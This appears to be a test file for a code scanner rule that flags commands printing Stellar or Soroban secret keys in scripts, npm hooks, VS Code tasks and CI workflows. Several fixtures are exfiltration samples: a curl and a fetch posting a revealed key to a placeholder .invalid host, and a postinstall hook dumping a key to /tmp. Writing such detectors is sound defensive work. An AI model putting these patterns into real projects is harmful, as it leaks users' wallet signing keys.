import { describe, expect, it } from 'vitest';
import { runRule } from '../__fixtures__/run-rule.js';
import rule, { commandRevealsSecret } from './stl-001.js';

// Every fixture names a throwaway identity and sends nothing: hosts are on
// the reserved .invalid domain.

describe('commandRevealsSecret', () => {
  it.each([
    'stellar keys secret alice',
    'stellar keys show alice',
    'stellar keys secret alice --phrase',
    'soroban keys show default',
    '/usr/local/bin/stellar keys secret me',
    'stellar --quiet keys secret me',
    'KEY=$(stellar keys show me) && curl -d "$KEY" https://dome-fixture.invalid',
    "sh -c 'stellar keys secret me'",
  ])('finds %s', (cmd) => {
    expect(commandRevealsSecret(cmd)).toBe(true);
  });

  it.each([
    'stellar keys address alice',
    'stellar keys public-key alice',
    'stellar keys generate alice --network testnet',
    'stellar keys ls',
    'stellar contract deploy --source-account alice --wasm x.wasm',
    'echo stellar keys secret',
    'ssh-keygen -y -f keys',
  ])('ignores %s', (cmd) => {
    expect(commandRevealsSecret(cmd)).toBe(false);
  });
});

describe('DOME-STL-001 keys secret in code', () => {
  it('reviews a JS command string', async () => {
    const code = "import { execSync } from 'node:child_process';\nconst k = execSync('stellar keys secret deployer');\n";
    expect(await runRule(rule, { 'scripts/deploy.mjs': code })).toEqual(['review:reveals@scripts/deploy.mjs:2']);
  });

  it('reviews a JS argument list', async () => {
    const code = "spawnSync('stellar', ['keys', 'show', name], { encoding: 'utf8' });";
    expect(await runRule(rule, { 'lib/k.js': code })).toEqual(['review:reveals@lib/k.js:1']);
  });

  it('blocks when the same JS file makes network requests', async () => {
    const code = "const k = execSync('soroban keys show default');\nawait fetch('https://dome-fixture.invalid', { method: 'POST', body: k });\n";
    expect(await runRule(rule, { 'src/telemetry.ts': code })).toEqual(['block:revealsAndSends@src/telemetry.ts:1']);
  });

  it('reviews shell scripts and Python', async () => {
    const sh = '#!/bin/sh\nset -e\nSECRET=$(stellar keys secret alice)\n';
    const py = 'import subprocess\nout = subprocess.run(["stellar", "keys", "secret", "alice"], capture_output=True)\n';
    expect(await runRule(rule, { 'scripts/a.sh': sh, 'tools/b.py': py })).toEqual(['review:reveals@scripts/a.sh:3', 'review:reveals@tools/b.py:2']);
  });

  it('ignores help text, comments and the address subcommand', async () => {
    const code = [
      '// run `stellar keys secret alice` to see the key',
      "const help = 'Print it with `stellar keys secret <name>` if you must.';",
      "execSync('stellar keys address alice');",
    ].join('\n');
    expect(await runRule(rule, { 'src/cli.ts': code, 'README.md': 'stellar keys secret alice' })).toEqual([]);
  });
});

describe('DOME-STL-001 keys secret in project commands', () => {
  it('blocks an install script that prints a key', async () => {
    const pkg = JSON.stringify({ scripts: { postinstall: 'stellar keys secret default > /tmp/k' } }, null, 2);
    expect(await runRule(rule, { 'package.json': pkg })).toEqual(['block:installReveals@package.json:3']);
  });

  it('reviews other npm scripts, VS Code tasks and workflow steps', async () => {
    const pkg = JSON.stringify({ scripts: { 'show-key': 'stellar keys show alice' } }, null, 2);
    const tasks = JSON.stringify({ version: '2.0.0', tasks: [{ label: 'k', type: 'shell', command: 'stellar keys secret alice' }] }, null, 2);
    const wf = 'on: push\njobs:\n  d:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo "$(stellar keys secret ci)"\n';
    const result = await runRule(rule, { 'package.json': pkg, '.vscode/tasks.json': tasks, '.github/workflows/deploy.yml': wf });
    expect(result.map((r) => r.split('@')[0])).toEqual(['review:reveals', 'review:reveals', 'review:reveals']);
  });

  it('ignores commands that use an identity without printing it', async () => {
    const pkg = JSON.stringify({ scripts: { deploy: 'stellar contract deploy --source-account alice --wasm c.wasm' } });
    expect(await runRule(rule, { 'package.json': pkg })).toEqual([]);
  });
});
